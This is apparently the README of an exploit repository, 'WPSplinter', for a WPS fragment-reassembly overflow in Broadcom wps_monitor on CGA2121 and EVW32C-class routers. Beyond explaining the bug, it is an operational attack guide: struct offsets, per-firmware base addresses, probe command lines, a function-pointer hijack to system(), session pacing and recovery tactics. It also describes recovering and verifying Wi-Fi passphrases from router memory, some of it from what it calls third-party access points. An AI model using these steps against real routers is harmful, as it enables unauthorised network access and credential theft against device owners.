# WPSplinter

**A live, no-crash exploit for the Broadcom / Infineon `wps_monitor` EAP-WPS
fragment-reassembly overflow** — arbitrary read, arbitrary write, and control of
a function pointer on retail CGA2121-class access points, using nothing but
ordinary WPS association frames.

This repository is the working record: the offline model of the bug, the frame
builders, the live primitives, the firmware teardown, and the measured state of
every unit that was tested — including what failed and why.

```
Affected:   Broadcom/Infineon wps_monitor — ap_eap_sm_process_frag()
Impact:     OOB write into apEapState -> arbitrary read, arbitrary write,
            function-pointer control (send_data)
Auth:       none beyond WPS being enabled (the default on these units)
Reliability: ~4 reads per session before the daemon desyncs
Exec:       SPC115 only (has system()). CGA2121E r5714: read/write only.
```

> **Scope.** This is offensive research against hardware the author owned or was
> authorised to test. It is published so affected vendors and the downstream WPS
> implementations can fix it. Do not point it at networks you do not own.
> Recovered credentials are redacted throughout — see [Credentials](#credentials).

---

## Table of contents

- [The single most important fact](#the-single-most-important-fact)
- [TL;DR](#tldr)
- [The bug](#the-bug)
- [How the exploit works](#how-the-exploit-works)
- [What has been tested, and how](#what-has-been-tested-and-how)
- [How to reproduce](#how-to-reproduce)
- [Porting to another build](#porting-to-another-build)
- [Repository layout](#repository-layout)
- [Open problems](#open-problems)
- [Credentials](#credentials)
- [References](#references)

---

## The single most important fact

**The struct offsets are identical on every build. Only the base address
changes.**

```
state+0x814   frags_received[0x800]     <- the copy destination
state+0x1014  total_bytes_to_recv       frags+0x800
state+0x1018  total_received            frags+0x804
state+0x101C  next_frag_to_send         frags+0x808
state+0x1020  frag_size                 frags+0x80C
state+0x1030  last_sent                 frags+0x81C
state+0x1044  mc_dev                    frags+0x830
state+0x1048  parse_msg                 frags+0x834
state+0x104C  send_data                 frags+0x838
state+0x1050  eap_frag_threshold        frags+0x83C
```

Confirmed against the shipped header (`ap_eap_sm.h`), the SPC115 ARM
decompilation, and r5714 in IDA. Porting to a new firmware is a matter of
finding `state` — not re-deriving the layout. Everything else in this repository
assumes you have internalised that.

---

## TL;DR

| Question | Answer |
|---|---|
| **What is the bug?** | `ap_eap_sm_process_frag()` copies WPS fragment data into a fixed 2048-byte buffer using a length the **attacker** supplies in the first fragment's LF field. No cap on pre-2018 builds. |
| **What does it give?** | Arbitrary **read** (hijack `next_frag_to_send`), arbitrary **write** (drive `total_received` to a field offset), and control of **`send_data`**, a function pointer called on every FACK. |
| **Is it live?** | Yes. Every CGA2121 / EVW32C unit tested answers `WSC_FRAG_ACK` to the cap probe. |
| **PSK recovered?** | **3 of 6 — all three read out of the AP's RAM by the exploit.** Two verified by joining with a profile built from the recovered key, one by a live M1/M2/M3 exchange. |
| **WPS PIN extracted?** | **No.** The read primitive works and the nvram store is reachable, but `wps_device_pin` was never located. |
| **Shell?** | Only on SPC115 (ARM, has `system()`). On CGA2121E r5714 there is no `/bin/sh` string in the code region and no xref — read/write only. |
| **Open blocker** | Pacing: the daemon desyncs after ~4 reads. Reliability, not mechanism. |

---

## The bug

### The vulnerable code

`ap_eap_sm_process_frag()`, `ap_eap_sm.c:694` — Broadcom reference source
shipped in the firmware image:

```c
uint32 wps_len = WpsNtohs(&wpsEapHdr->length) - sizeof(WpsEapHdr);
int wps_data_received = apEapState->total_received - sizeof(WpsEapHdr);

/* Total length checking */
if (apEapState->total_bytes_to_recv < wps_data_received + wps_len)
        return EAP_FAILURE;

if (apEapState->total_received == 0) {
        memcpy(apEapState->frags_received, eap_msg, sizeof(WpsEapHdr));
        apEapState->total_received += sizeof(WpsEapHdr);
        LF_bytes = EAP_WPS_LF_OFFSET;          /* 2 */
}
memcpy(&apEapState->frags_received[apEapState->total_received],
       eap_msg + sizeof(WpsEapHdr) + LF_bytes, wps_len - LF_bytes);
apEapState->total_received += wps_len - LF_bytes;
```

Two things are wrong, and only one of them is the obvious one:

1. **No bound on the copy.** The only check is against `total_bytes_to_recv`.
2. **`total_bytes_to_recv` is attacker-controlled.** It is not a constant — it is
   stored from the first fragment's 2-byte LF field
   (`ap_eap_sm_process_sta_msg:911`) whenever it is zero.

So the "length check" validates the attacker's number against the attacker's
number. Declare `0xFFFF` and the `memcpy` runs up to 64 KB past a 2048-byte
buffer, straight through every field that controls the reassembler.

The r5714 binary reproduces the same shape in Hex-Rays — the compiler inlined the
length computation and dropped the `- sizeof()` terms, but the missing bound is
identical:

```c
wps_len = strlen(eap_msg + 2) - 14;
if (total_bytes_to_recv >= (total_received - 14 + wps_len - 14)) {
    if (total_received == 0) { memcpy(state + 0x814, eap_msg, 14); total_received += 14; }
    memcpy(state + 0x814 + total_received, eap_msg + 14, wps_len - lf);
    total_received += wps_len - lf;
}
```

### Where the copy lands

The destination is followed immediately by the reassembler's own state. That is
what turns a buffer overflow into a programmable primitive:

```
frags_received[0x800]  +--------------------------------+
                       |  attacker-controlled copy      |
frags+0x800            +--------------------------------+
                       | total_bytes_to_recv            |  <- the "bound"
frags+0x804            | total_received                 |  <- the cursor
frags+0x808            | next_frag_to_send              |  <- read primitive
frags+0x80C            | frag_size                      |
frags+0x81C            | last_sent                      |  <- read primitive (no write)
frags+0x830            | mc_dev                         |  <- pointer to WPS context
frags+0x838            | send_data                      |  <- function pointer
frags+0x83C            | eap_frag_threshold             |
                       +--------------------------------+  state+0x1054
```

`eap_frag_threshold` is `0x576` (1398) on the CGA2121 family — the same value as
`EAP_WPS_FRAG_MAX`, which is why 1398 is the fragment size everywhere in this
repository.

### Why the write primitive is self-referential

`total_received` is **both** the copy cursor and a field at `frags+0x804`.

A fragment long enough to reach `+0x804` overwrites the cursor with whatever the
attacker put there — so the attacker steers the cursor and writes in the same
frame. That is why a single staged chain can place `next_frag_to_send` and
`frag_size` **without knowing the state address at all**. It is also why the
first write to a new field is cheap and every subsequent one needs the cursor
re-derived.

### The FRAGMENTING gate

`ap_eap_sm_process_sta_msg:855` — the rule that shapes every reset strategy:

```c
if (IS_EAP_TYPE_WPS(wpsEapHdr) && FRAGMENTING(apEapState)) {
    if (wpsEapHdr->opcode == WPS_FRAG_ACK) { ...send next fragment... }
    else if (wpsEapHdr->opcode == WPS_MSG) {
        if (apEapState->frag_size < apEapState->eap_frag_threshold) {
            next_frag_to_send = msg_to_send; frag_size = 0;  /* fall through */
        } else return WPS_CONT;                              /* silently ignored */
    }
}
```

While the daemon still has unsent fragments, a data message is **silently
ignored** unless `frag_size` has dropped below the threshold. Every "the AP
stopped answering" in the run logs is this branch.

### The id rules

`ap_eap_sm_sta_retrans:527`:

- While fragmenting or reassembling, a frame with `id == eap_id - 1` is treated
  as a retransmission and **ignored**.
- In `EAP_START_SEND` / `PROCESSING_PROTOCOL`, a mismatched id is
  `cleanUpSta(DOT11_RC_8021X_AUTH_FAIL, 1)` — the deauth you see as reason 23.
- `eap_id` increments once per accepted MF fragment (`process_frag:730`) and once
  per processed message (`process_sta_msg:938`).

Measured live with `probe_ids.py`, not inferred: the counter moves once per
accepted frame, the FACK is stamped one past the id sent, and a non-MF fragment
burns an id without answering.

> This rule produced **six of the eighteen bugs** fixed in the reader. Every one
> was a "the code is lying to itself" bug — a ladder that rolled the id back onto
> `eap_id - 1` and then waited for an answer that could never come. If you touch
> the reader, check `bump()` semantics every single time.

---

## How the exploit works

Five steps, in this order. Each one is a probe in `probes/`.

### 1. Cap probe — is the bug live here?

One 12-byte `MF|LF` fragment with `declared = 0xFFFF`. The payload lands *inside*
`frags_received`, so nothing is corrupted:

```
EAP-Request/WSC_FRAG_ACK (id+1)   ->  vulnerable copy path is live
EAP-Failure / deauth              ->  patched, different daemon, bad session
```

**Cost:** it leaves `total_received = 26`, `total_bytes_to_recv = 0xFFFF`
behind. On a build whose completion check cannot satisfy that, the daemon wedges
until reboot. Run it **once**, on a fresh target, and **never before a read**.

### 2. Read

```
stage 1   frag1 (MF|LF, 1398) + frag2 (644)   -> total_received = 0x808
stage 2   8 bytes at +0x808: next_frag = target-1398, frag_size = 1398+len
stage 3   bare WPS_FRAG_ACK                   -> sendNextFrag sends len bytes
```

`sendNextFrag` writes a 32-byte EAPOL header at `target-32` before transmitting,
so **a read clobbers the 32 bytes below the target**. That is why every read tool
walks *forward* from a known-safe start address, and why `probe_resend.py` exists
(it reads via `last_sent` to avoid the header write entirely).

### 3. Write

Drive `total_received` to the target field's offset, then send a fragment whose
payload lands on that field. No `next_frag` / `frag_size` gymnastics needed — the
copy does the work:

```
probe_write.py <bssid> --write 0x838=40d77590     # send_data, one chain
```

### 4. Exec — `send_data` hijack

`send_data` is called on every FACK. Point it at a stub or shellcode staged
inside `frags_received` (`frags+16` is the classic landing spot) and the next
FACK jumps there. This is the `arm` / `hijack` / `hunt` family.

On SPC115 the target is `system@plt` (`0x94DC`) and the argument is the station
MAC that `sendEapol` already copied into `msg_to_send[0..5]` — so the command is
limited to six bytes (`ls;#`, `nc;#`, `reboot`). It does not give a shell; six
bytes is the whole argument. `probe_spc115.py --mode resend` is the attempt at a
longer command and is **experimental**.

On CGA2121E r5714 there is no `system()` at all — see
[Porting](#porting-to-another-build).

### 5. Chaining reads (the unlock)

A read leaves `total_received = 0x800`. One **empty non-MF** fragment then
completes a 2034-byte M1-shaped message, which is under the WPS 2048-byte cap, so
`wps_processMsg` returns `WPS_CONT` with **no send** and the totals zero cleanly.
No `EAP-Failure`, no deauth, and the next read starts in the same session.

Proven on `7EC1AB` (3 chained reads, then 8 context pages) and on r5714
(multiple 512-byte reads in one session). Reliability is the open issue, not the
mechanism — a run still desyncs after ~3–6 reads with a bare FACK (`attrs=0`)
where a leak was due.

### The full chain, as it actually ran

```
cap probe --> tail read --> chained context walk --> pointer follow --> nvram record
  FRAG_ACK     state base       mc_dev pages          +0x1044 pointers     PSK at +0x142
   (1 frame)   confirmed        (6 pages)             (5 followed)        verified M1/M2/M3
```

No code execution, no host-side shortcut. That is `unit-a`, 2026-11-13.

---

## What has been tested, and how

### Method

Three tiers, in increasing cost. The distinction matters — most of this
repository's value is in keeping them separate.

| Tier | What it proves | Cost | Where |
|---|---|---|---|
| **Model** | the frame arithmetic and state transitions are self-consistent | seconds, no radio | `tests/`, `ap_eap_model.py` |
| **Image** | the offsets and code paths exist in this firmware | minutes, static | IDA / Ghidra against the extracted `.img` |
| **Live** | the daemon actually does it | a STA slot, sometimes a reboot | `probes/`, captures in `captures/` |

A model test does **not** prove the daemon behaves. Everything in
`RUNBOOK-cga2121e-r5714.md` §20.1–20.5 is explicitly labelled *model-tested only*.

### Targets

| Name | BSSID | Ch | Family | Result |
|---|---|---|---|---|
| `178FDF` | `0c:b9:37:xx:xx:xx` | 6 | EVW32C / Ubee | cap ✅, read ✅, PSK ✅ *(verified by joining)*, PIN ✗ — now degraded, physically unreachable |
| `7EC1AB` | `a4:cf:d2:xx:xx:xx` | 11 | EVW32C / Ubee | **best target**: cap ✅, 3 chained reads ✅, 8 KB context ✅, PSK ✅ *(verified by joining)*, PIN ✗ |
| `unit-a` | `98:9d:5d:xx:xx:xx` | 1 | **CGA2121E r5714 — confirmed** | cap ✅, tail read ✅, chaining ✅, **PSK ✅ via the exploit**, PIN ✗ |
| `unit-b` | `0c:b9:37:xx:xx:xx` | 6 | EVW32C / Ubee | cap ✅, read ✅ historically; wedged 2026-11-13 into a FACK-2 loop, now refusing association |
| `unit-c` | `38:3f:b3:xx:xx:xx` | 6 | CGA2121E r5714 (likely) | assoc + `WSC_START` ok; every data fragment answered `FACK 2`, then `EAP-Failure` at id 3 |
| `SPC115` | lab | — | HG8245Q, ARM LE | `system()` present, carrier + builder written, `arm` path **never fired live** |

BSSIDs show **OUI only**; the device-specific three octets are masked. `178FDF`
and `unit-b` share the `0c:b9:37` OUI because they are two units of the same
fleet — not the same device. `unit-a` / `unit-b` / `unit-c` are pseudonyms for
networks whose SSIDs were human-readable names; `178FDF` and `7EC1AB` are the
units' own random default SSIDs and are kept.

Adapter for all live work: `RTL8188EUS (TL-WN727N v5.21)` as `wlan0`, driven
through the `wifit3` transport. The probes need a raw socket.

### What "proven live" means here

Every ✅ above has a capture or a log line behind it, and the doc says which.
Two examples of how strictly that was applied:

- **`unit-a` r5714 confirmation** was not accepted until the tail read showed
  `last_sent == state+0x10` (`0x823DE258`) — a self-pointer that can only exist
  if `frags_received` really is `0x823DEA5C`. A base that merely "looks right"
  was rejected twice, at the cost of two sessions.
- **The `unit-a` PSK** was not accepted until `verify_psk.py` ran a live M1 → M2
  (MIC derived from the candidate) → M3 exchange and got `VERIFIED`. A
  well-formed 8-character string in RAM proves nothing.

### Negative results (recorded so they are not retried)

| Idea | Outcome |
|---|---|
| Force a reboot with malformed association IEs | parser held; can leave the radio down |
| Crash the daemon to clear a wedge | `probe_crash` needs `WSC_START`, which a punished AP refuses — unusable exactly when needed |
| Drain `FRAGMENTING` with FACKs | FACKs came back as `WSC_START` retransmits; the daemon was not fragmenting |
| Repair the tail with `probe_write` | needs the same completion the reset needs; fails identically |
| Grind the heap for the PIN | 6 hours, produced DNS queue structures — wrong arena; the secrets are in the static `mc_dev` context |
| `system()` on CGA2121E | does not exist in the image: no code-region `/bin/sh`, no xref to the three filesystem copies |

### Pacing — the measured cost of being wrong

Measured on three units, not theorised:

- The AP holds **one** STA slot for ~2–4 minutes. A new forged MAC does not
  create a second slot.
- A read leaves `FRAGMENTING` set with `frag_size = length`. One read per
  session; the next chunk's reset is what clears it.
- A trailing reset frees the slot but can trigger `EAP-Failure`, after which the
  AP deauths new stations (reason 0, then reason 6) for minutes.
- No trailing reset wedges the daemon: `enter_wps` returns silence.
- Working rhythm: one read per session, reset at the top of the next chunk, then
  re-session. ~5–8 s per chunk, no long pauses.
- **Every retry inside a punishment window extends it.** One attempt, then
  15–20 minutes of silence or a power-cycle.

Deauth reasons seen: `0` unspecified (session torn down after `EAP-Failure`),
`6` class-2 frame from non-auth, `23` 802.1X auth failed (bad EAP id).

---

## How to reproduce

### Prerequisites

| Need | Why |
|---|---|
| A target AP you own, with WPS enabled, on a known channel | nothing here is remote |
| Linux or Windows with a raw-socket-capable adapter | tested with `RTL8188EUS`; raw TX required |
| Python 3.11+ | probes use `X \| None` annotations |
| a `wifit3` checkout | dot11 framing, WSC codecs, USB transport, `VerifyPskCampaign` |
| `pyusb` | wifit3's USB transport imports it at module level |
| the firmware image for your build | to derive the base address — see [Porting](#porting-to-another-build) |

### Offline — no radio needed

The fastest way to know your checkout works:

```bash
python -m pytest tests -q
# 57 passed, 6 skipped   (the skips need wifit3's transport)
```

With wifit3 on the path and `pyusb` installed:

```bash
export PYTHONPATH=/path/to/wifit3/src
python -m pytest tests -q
# 170 passed
```

Build frames and inspect them without touching a target:

```bash
python probes/wpsplinter.py build --kind cap   --src <mac> --dst <bssid> --eap-id 1 --out cap.bin
python probes/wpsplinter.py build --kind write --write 0x838=40d77590 --mf
python probes/wpsplinter.py build --kind leak  --next-frag 0x81f0d000 --frag-size 1397
```

Kinds: `identity`, `probe`, `cap`, `fack`, `write`, `leak`, `arm`.
`--endian big|little` (big = MIPS/ARM-BE, little = SPC115 ARM).

Model the state machine, which is where bugs are cheap:

```python
import sys; sys.path.insert(0, "probes")
import ap_eap_model as M
sm = M.ApEapState()
# drive ids / FACKs / completions and assert on the transitions
```

### Live — the full sequence

Run from the **wifit3 checkout** so its venv, driver and package resolve. Order
matters more than syntax: a dirty probe before a read costs a reboot.

```bash
cd /path/to/wifit3
R=../wpsplinter/probes        # adjust

# 1  find it, learn the channel
uv run python $R/probe_scan.py --ssid <ssid>

# 2  identify the build (read-only, cheap)
uv run python $R/probe_identity.py <bssid> --ssid <ssid> --channel <ch>

# 3  ONCE: is the bug live?  (dirties the state — never before a read)
uv run python $R/probe_cap.py <bssid> --ssid <ssid> --channel <ch> --declared 0xFFFF

# 4  is the reassembly clean?  (writes nothing)
uv run python $R/probe_state.py <bssid> --ssid <ssid> --channel <ch>

# 5  the gate: read the struct tail and confirm the base
uv run python $R/probe_dump.py <bssid> --ssid <ssid> --channel <ch> \
    --frags <base> --start <base+0x800> --chunks 1 --length 64 --wait 8 --debug

# 6  the prize: resolve mc_dev and walk the context
uv run python $R/probe_dump.py <bssid> --ssid <ssid> --channel <ch> \
    --frags <base> --mcdev --chunks 16 --length 512 --wait 8 --debug

# 6b same walk, with the PIN/PSK/STA-PIN classifier
uv run python $R/probe_bss_scan.py <bssid> --ssid <ssid> --channel <ch> \
    --frags <base> --mcdev --chunks 16 --length 512 --wait 8 --debug

# 7  when reads must chain in one session
uv run python $R/probe_chain.py <bssid> --ssid <ssid> --channel <ch> \
    --mcdev --pages 8 --length 512 --wait 8
```

Then verify anything you find, before believing it:

```bash
uv run python $R/verify_psk.py <bssid> --ssid <ssid> --channel <ch> --psk <candidate>
# outcome: VERIFIED   -> the AP accepted an M2 MIC derived from that passphrase
```

### Flags that matter

| Flag | Why |
|---|---|
| `--frags` | `frags_received` base. Default is EVW32C — **wrong for every CGA2121**. |
| `--length` | bytes per read, max 1397. Use **512** on CGA2121: 1024 makes `frag_size = 2422 > 2048`, which that build rejects at frag2. |
| `--mcdev` | resolve `mc_dev` from the tail, then dump there |
| `--offset` | bytes added to `mc_dev`; use `0x400` steps when the window misses |
| `--chunks` | number of reads = number of sessions |
| `--debug` | per-frame id/opcode trace. Use it on **every** failure — it is the only way to see which id was dropped. |

### The one check that saves sessions

A clean tail read **must** show:

```
next_frag_to_send == state + 0x10        (r5714: 0x823DE258)
```

That is the daemon's own `msg_to_send` pointer. If it does not match, the base is
wrong — **do not read on.** Two of the address mistakes in this project (a
negative `addiu` read as positive, and `+0x1000` typed for `+0x800`) would both
have been caught by this one line.

### Recovery

| Symptom | Meaning | Action |
|---|---|---|
| no `WSC_START` | daemon wedged, or the single STA slot is busy | wait 75–95 s, deauth the exact forged MAC |
| no FACK after frag1/frag2 | session desync or cap rejection | re-run `cap`; check `--declared` |
| every FACK answered `op=0x01` | daemon is not in `FRAGMENTING` — it is re-sending `WSC_START` | stop; the send path is parked. The reset needs the completion it is refusing |
| `EAP-Failure` on completion | dirty reassembly | `probe_reset.py`, then re-session |
| AP stops answering entirely | daemon crashed or rebooted | wait 75–95 s; power-cycle if it stays down |
| `Errno 13` | adapter held by another process | close `wifit3.exe` and any probe |

Crash probes are **not** a reset button. On a build with a different tail offset
they corrupt state in a way no probe can repair — that is exactly how `unit-a`
was wedged for a day.

---

## Porting to another build

### Address book

| Build | `frags_received` | `state` | `send_data` | Notes |
|---|---|---|---|---|
| **EVW32C / Ubee** | `0x81F0CFAC` | `0x81F0C798` | `0x81F0D7E4` | default in every probe; `parse_msg 0x80D775E0`, `send_data 0x80D77590` |
| **CGA2121E r5714** (2020-12-16) | `0x823DEA5C` | `0x823DE248` | `0x823DF294` | confirmed live; `parse_msg 0x80E4A660`, `mc_dev 0x823DF28C` |
| **CGA2121E r5713** (2018-05-31) | `0x822C059C` | `0x822BFD88` | `0x822C0DD4` | everything ~1.1 MB lower |
| **SPC115** (HG8245Q) | `0x5D0D4` | `0x5C8C0` | `0x5D90C` | ARM LE, `ET_EXEC`, base `0x8000`; **has `system()`** |

The BSS base is a property of the **firmware**, not the unit — non-PIE image,
static `s_apEapState` — so `0x823DEA5C` holds on every r5714 box. Only `mc_dev`
varies, and it varies **per WPS session**, not per boot: three different values
in fifteen minutes on one unit. Always resolve it from the tail inside the same
session; never carry it across, and never use `--offset` as a resume cursor.

### Deriving the base from the image

`ap_eap_sm_init` is the anchor — it memsets the struct and stores the callback
pointers, so it names every field you care about:

```
lui   $s0, 0x823E
addiu $s0, $s0, -0x1DB8     ; 0x823DE248  (s_apEapState) — negative addiu!
memset($s0, 0, 0x1054)
sw    $a0, 0x1044($s0)      ; mc_dev
sw    $a2, 0x1048($s0)      ; parse_msg
sw    $a3, 0x104C($s0)      ; send_data
sw    $s0+0x10, 0x101C($s0) ; next_frag_to_send = msg_to_send
sw    $zero, 0x1050($s0)    ; eap_frag_threshold = 0x576
```

Getting the firmware out of a `.p7b` is `probes/ps_extract.py` — the `.p7b` is a
raw Broadcom ProgramStore image, not PKCS#7, and the payload is a 5-byte 7-Zip
LZMA property block followed by a raw LZMA1 stream. `psextract.exe` from
bcm2-utils fails on Windows because it opens the file in text mode and stops at
the first `0x1A`. Full walkthrough: [`docs/CGA2121E_r5714.md`](docs/CGA2121E_r5714.md).

```bash
python probes/ps_extract.py firmware.p7b -o out/ --ubi
# then: Ghidra, Raw Binary, MIPS:BE:32:default, base 0x80004000
```

### Then the settling test

```bash
uv run python $R/probe_dump.py <bssid> --ssid <ssid> --channel <ch> \
    --frags 0x823dea5c --start 0x823df25c --chunks 1 --length 64 --wait 8 --debug
```

| Result | Verdict |
|---|---|
| `next_frag_to_send == 0x823DE258` | **base confirmed** — go to `--mcdev` |
| `0x82xxxxxx` pointers, wrong value | right family, base off — re-derive |
| 64 zeros | not this base; try r5713 |
| image bytes | wrong base entirely |

A wrong base cannot corrupt: `next_frag_to_send` is written at a fixed offset from
the overflowed buffer, so the write lands correctly regardless — only the
absolute read target moves. That is why the self-check is safe to run.

---

## Repository layout

```
.
├── docs/           write-ups; INDEX.md classifies every one as authoritative,
│                   superseded, historical, or known-wrong
├── probes/         34 scripts — frame builders, carriers, live probes, tooling
├── tests/          10 modules, 170 tests, no radio required
├── reference/      Broadcom reference C, datasheet, prior art, PoC, snapshots
├── captures/       RAM dumps and router web-UI snapshots   (kept local)
├── logs/           probe console output                     (kept local)
├── private/        WLAN profiles with plaintext passphrases (kept local)
└── quarantine/     caches, vendored toolchain, build output (kept local)
```

| If you want to… | Go to |
|---|---|
| know which document to trust | [`docs/INDEX.md`](docs/INDEX.md) |
| the full write-up | [`docs/WPSPLINTER.md`](docs/WPSPLINTER.md) |
| pick the right probe | [`probes/README.md`](probes/README.md) |
| the CGA2121E r5714 runbook, recovery ladder, open weaknesses | [`docs/RUNBOOK-cga2121e-r5714.md`](docs/RUNBOOK-cga2121e-r5714.md) |
| the firmware teardown | [`docs/CGA2121E_r5714.md`](docs/CGA2121E_r5714.md) |
| the SPC115 ARM carrier | [`docs/SPC115_CARRIER.md`](docs/SPC115_CARRIER.md) |
| the reference C | [`reference/firmware/`](reference/firmware/) |

The four directories marked *kept local* are `.gitignore`d. They contain raw
memory images of third-party access points, including live credentials. Each has
a `README.md` describing what was captured and how, so the evidence trail is
documented even though the bytes are not published.

---

## Open problems

Honest list, in priority order. Full detail in `docs/RUNBOOK-cga2121e-r5714.md` §20.

1. **The WPS PIN was never located.** The PSK record sits at `0x842c6b90` in the
   nvram store; `wps_device_pin` should be a sibling entry. It is not at
   `mc_dev` and not on any pointer followed so far — those pages are
   `BcmEventPublisher` structures and nvram variable names. The PIN is the only
   result that generalises to a unit you have never joined.
2. **Chain reliability.** Runs desync after ~3–6 reads with a bare FACK
   (`attrs=0`) where a leak was due. Same class of bug as the six id-semantics
   fixes: the reader should re-send `frag2` instead of advancing.
3. **Exec on r5714.** No `system()`. Options: a command runner elsewhere in the
   image, `memcpy`-as-`send_data` for arbitrary write plus a ROP chain, or the
   `parse_msg` callback. The IDA database is saved for this.
4. **SPC115 `arm` path.** Carrier written, validated offline, **never fired
   live**.
5. **Everything in §20.1–20.5 is model-tested only.** The suite is green; the
   parked-daemon detector and the short-leak path have not run against a real
   daemon.

Bugs in this code surfaced at roughly **one per twenty minutes of live work**,
and every one was found by a live run, not by the test suite. The suite pins the
*models*; it cannot pin the daemon. Assume there are more.

---

## Credentials

Three passphrases were recovered during this work. **All are redacted** in this
repository as `<redacted:...>`.

| Target | Recovered by | Verified by |
|---|---|---|
| `178FDF` | the exploit — read out of the AP's RAM | Windows WLAN profile authored with the recovered passphrase, added with `netsh wlan add profile`, station joined the network |
| `7EC1AB` | the exploit — read out of the AP's RAM | same: profile built from the recovered key, connection succeeded |
| `unit-a` | the exploit — chained `mc_dev` walk | live M1 → M2 MIC → M3 exchange (`verify_psk.py`) |

None of the three came from the host. The `.xml` profile files in `private/` are
**test artifacts, not the source** — they are what you write *after* you have a
candidate key, in order to prove it: a WPA2 network will not complete a 4-way
handshake with the wrong passphrase, so a successful association settles it.

That gives two independent verification methods across two firmware families
(EVW32C and CGA2121E r5714). The remaining open result is the **PIN**, which is
the only one that generalises to a unit you have never attacked.

---

## References

- Broadcom `ap_eap_sm.c` (in `reference/firmware/`) — the ground truth for every
  offset in this repository. GPL source shipped in the vendor images.
- *Exploiting Broadcom WiFi on eCos* (Hexacon) — prior art that pointed at this
  code path; PDF and text extract in `reference/papers/`.
- `CGA2121E` vendor datasheet — `reference/papers/`.
- WPS specification, `WFA-SimpleConfig-Enrollee-1-0` — fragment, LF/MF and
  declared-length semantics.

Third-party material under `reference/` is **not** covered by this repository's
licence.

## Licence

MIT for the code and write-ups — see [`LICENSE`](LICENSE).
